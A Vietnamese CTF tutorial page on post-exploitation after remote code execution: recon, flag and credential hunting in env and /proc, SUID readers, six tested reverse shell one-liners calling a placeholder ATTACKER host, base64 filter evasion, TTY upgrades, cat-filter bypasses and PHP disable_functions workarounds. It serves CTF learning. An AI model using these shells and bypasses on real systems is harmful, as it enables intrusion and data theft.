# Sau khi có RCE

Chạy được lệnh trên server là một cảm giác rất phê, nhưng chưa phải là xong bài. Flag có thể nằm ở chỗ bạn chưa nghĩ tới, hoặc chỉ root mới đọc được, hoặc bạn chỉ chạy được lệnh mà không thấy kết quả. Trang này giúp bạn đi nốt quãng đường cuối.

## Mục lục

- [Mình là ai, đang ở đâu](#mình-là-ai-đang-ở-đâu)
- [Tìm flag](#tìm-flag)
- [Khi flag chỉ root mới đọc được](#khi-flag-chỉ-root-mới-đọc-được)
- [Reverse shell](#reverse-shell)
- [Nâng cấp lên shell đầy đủ](#nâng-cấp-lên-shell-đầy-đủ)
- [Đọc tệp khi bị giới hạn lệnh](#đọc-tệp-khi-bị-giới-hạn-lệnh)
- [Có RCE ở mức ngôn ngữ nhưng không có shell](#có-rce-ở-mức-ngôn-ngữ-nhưng-không-có-shell)
- [PHP bị khoá hàm chạy lệnh](#php-bị-khoá-hàm-chạy-lệnh)
- [Cư xử đẹp trên máy của ban tổ chức](#cư-xử-đẹp-trên-máy-của-ban-tổ-chức)

## Mình là ai, đang ở đâu

Vài lệnh đầu tiên nên chạy để nắm tình hình:

```bash
id; hostname; pwd
cat /etc/os-release        # hệ điều hành gì: Debian, Alpine...
ls -la                     # thư mục làm việc của ứng dụng
ls -la /
env                        # biến môi trường: flag, mật khẩu cơ sở dữ liệu, khoá bí mật...
```

Nếu kết quả không in ra được, xem [Đưa dữ liệu ra ngoài](05-Dua-Du-Lieu-Ra-Ngoai.md) để chọn kênh khác.

## Tìm flag

Trang [Tìm và lấy flag](09-Tim-Va-Lay-Flag.md) gom cách dò cho mọi trường hợp, kể cả khi bạn chưa có shell, kèm một lệnh dò trọn gói đã chạy thử. Mục này là bản rút gọn cho lúc đã chạy được lệnh.

Những chỗ flag hay nằm, xếp từ hay gặp nhất:

```bash
cat /flag /flag.txt /app/flag* /home/*/flag* 2>/dev/null
env | grep -i flag
cat /proc/1/environ | tr '\0' '\n'               # biến môi trường của tiến trình đầu tiên
ls -la / /app /srv /opt /home /root /tmp 2>/dev/null
```

Chưa thấy thì tìm có giới hạn, đừng quét cả ổ đĩa:

```bash
find / -maxdepth 4 -iname '*flag*' 2>/dev/null
grep -rIl 'FLAG{' /app /srv /home /var/www 2>/dev/null     # thay FLAG{ bằng định dạng flag của giải
```

Flag cũng có thể nằm **trong cơ sở dữ liệu**. Tìm thông tin kết nối trong tệp cấu hình của ứng dụng (`.env`, `config.php`, `settings.py`, `application.properties`), rồi truy vấn bằng công cụ có sẵn (`mysql`, `psql`, `sqlite3`) hoặc bằng chính ngôn ngữ của ứng dụng:

```bash
python3 -c "import sqlite3;print(sqlite3.connect('/app/app.db').execute('select * from flags').fetchall())"
```

## Khi flag chỉ root mới đọc được

Bài web hiếm khi bắt bạn leo thang đặc quyền phức tạp. Nếu `/flag` chỉ root đọc được, thường ban tổ chức để sẵn một chương trình đọc flag có bit SUID:

```bash
ls -la /readflag* /get_flag* /getflag* 2>/dev/null
find / -perm -4000 -type f 2>/dev/null          # các chương trình chạy với quyền chủ sở hữu
sudo -l 2>/dev/null
getcap -r / 2>/dev/null                         # chương trình có capability đặc biệt
```

Một số bài bắt `/readflag` trả lời một câu hỏi (ví dụ giải phép tính) trước khi in flag. Khi đó viết một script nhỏ đọc câu hỏi, tính, rồi gửi đáp án vào chương trình.

## Reverse shell

Reverse shell giúp bạn có một phiên làm việc tương tác. Nhưng nhiều máy chủ CTF **chặn kết nối ra ngoài**. Nếu bạn đã thấy được kết quả lệnh ngay trong phản hồi thì chưa chắc cần reverse shell.

Trên máy có IP công khai của bạn, mở cổng nghe:

```bash
nc -lvnp 4444
```

Trên máy đích, chọn một dòng phù hợp với chương trình có sẵn:

```bash
bash -c 'bash -i >& /dev/tcp/ATTACKER/4444 0>&1'
rm -f /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh -i 2>&1|nc ATTACKER 4444 >/tmp/f
busybox nc ATTACKER 4444 -e sh
python3 -c 'import os,pty,socket;s=socket.socket();s.connect(("ATTACKER",4444));[os.dup2(s.fileno(),f) for f in (0,1,2)];pty.spawn("sh")'
php -r '$s=fsockopen("ATTACKER",4444);exec("sh <&3 >&3 2>&3");'
node -e 'sh=require("child_process").spawn("sh");c=require("net").connect(4444,"ATTACKER",()=>{c.pipe(sh.stdin);sh.stdout.pipe(c);sh.stderr.pipe(c)})'
```

Cả sáu dòng trên đã được chạy thử trong một mạng Docker nội bộ (Debian, Alpine, PHP 8.3, Node.js 22). Vài điểm hay vấp:

- `/dev/tcp/...` là tính năng của **bash**. Debian dùng `dash` làm `/bin/sh`, Alpine dùng `busybox`. Vì thế phải bọc trong `bash -c '...'`, và nếu máy không có bash thì dùng dòng khác.
- Payload có nhiều ký tự đặc biệt dễ bị bộ lọc chặn. Mã hoá base64 rồi giải trên máy đích: `echo YmFzaCAtYyAn...|base64 -d|sh`.
- `ATTACKER` phải là IP hoặc tên miền máy của bạn, không phải `localhost`.

## Nâng cấp lên shell đầy đủ

Reverse shell thô không có phím mũi tên, `Ctrl+C` là mất phiên. Nâng cấp như sau:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'     # hoặc: script -qc /bin/bash /dev/null
# Nhấn Ctrl+Z để tạm đưa phiên về nền, rồi gõ trên máy của bạn:
stty raw -echo; fg
# Quay lại phiên trên máy đích:
export TERM=xterm
```

## Đọc tệp khi bị giới hạn lệnh

Bộ lọc chặn `cat`? Có rất nhiều chương trình khác in được nội dung tệp. Các dòng dùng lệnh shell trong bảng đã được chạy thử với bash, dash và BusyBox:

| Lệnh | Ghi chú |
|---|---|
| `tac /flag`, `head /flag`, `tail /flag`, `more /flag`, `nl /flag` | Thay thế quen thuộc nhất |
| `rev /flag` | In từng dòng bị đảo ngược, đảo lại bằng tay hoặc bằng `rev` lần nữa |
| `sort /flag`, `uniq /flag`, `paste /flag` | Với flag một dòng thì in y nguyên |
| `grep . /flag`, `sed '' /flag`, `awk 1 /flag`, `cut -c1- /flag` | Công cụ xử lý văn bản đều đọc được tệp |
| `base64 /flag`, `od -c /flag`, `xxd /flag` | In dạng mã hoá, hữu ích khi tệp có ký tự lạ. `xxd` thường không có trên image Debian rút gọn |
| `diff /flag /dev/null` | In các dòng khác nhau, tức toàn bộ tệp |
| `dd if=/flag` | Đọc khối dữ liệu thô |
| `while read l; do echo $l; done </flag` | Chỉ dùng tính năng có sẵn của shell |
| `echo $(</flag)` | Chỉ bash |
| `. /flag` | Shell cố chạy nội dung tệp như lệnh, thông báo lỗi `...: not found` chứa luôn nội dung |
| `python3 -c "print(open('/flag').read())"` | Khi có Python |
| `php -r 'readfile("/flag");'` | Khi có PHP |

Không có `ls`? Liệt kê thư mục bằng chính shell:

```bash
echo /*
echo /app/.*  /app/*
printf '%s\n' /*
find / -maxdepth 1
```

## Có RCE ở mức ngôn ngữ nhưng không có shell

Nhiều khi bạn chạy được mã Python, JavaScript, PHP (qua template injection, eval, deserialization) nhưng hàm chạy lệnh bị chặn. Không sao, đọc tệp không cần shell:

| Ngôn ngữ | Liệt kê thư mục | Đọc tệp | Chạy lệnh |
|---|---|---|---|
| Python | `__import__('os').listdir('/')` | `open('/flag').read()` | `__import__('os').popen('id').read()` |
| Node.js | `require('fs').readdirSync('/')` | `require('fs').readFileSync('/flag','utf8')` | `require('child_process').execSync('id').toString()` |
| PHP | `print_r(scandir('/'))` | `echo file_get_contents('/flag');` | `system('id');` |
| Ruby | `Dir.entries('/')` | `File.read('/flag')` | `` `id` `` |
| Java | `java.nio.file.Files.list(java.nio.file.Paths.get("/"))` | `new String(java.nio.file.Files.readAllBytes(java.nio.file.Paths.get("/flag")))` | `Runtime.getRuntime().exec("id")` |

Ở Node.js, nếu không có `require` trong phạm vi (template, sandbox), thử `process.mainModule.require('fs')`. Với ứng dụng viết theo kiểu ES module (không có `mainModule`), Node.js từ bản 22.3 và 20.16 có `process.getBuiltinModule('fs')`.

## PHP bị khoá hàm chạy lệnh

Nhiều bài PHP khoá `system`, `exec`... bằng `disable_functions`.

- Xem danh sách bị khoá: `phpinfo();` hoặc `echo ini_get('disable_functions');`.
- **Lấy flag thường không cần chạy lệnh**: `print_r(scandir('/'))`, `echo file_get_contents('/flag');`, `readfile('/flag')`, `highlight_file('/flag')`, `print_r(glob('/*'))`.
- Thử các hàm hay bị bỏ sót: `shell_exec`, `passthru`, `popen`, `proc_open`, `pcntl_exec`, toán tử backtick.

## Cư xử đẹp trên máy của ban tổ chức

Nhiều bài dùng chung một máy cho mọi người chơi. Hãy:

- Không xoá, không sửa tệp của bài, không dừng tiến trình của ứng dụng.
- Không chạy vòng lặp vô hạn hay lệnh tốn tài nguyên.
- Không để lại webshell công khai mà người khác nhặt được. Nếu phải ghi tệp, đặt tên khó đoán và xoá sau khi xong.
- Không đổi mật khẩu admin hay dữ liệu dùng chung, trừ khi đề bài yêu cầu.
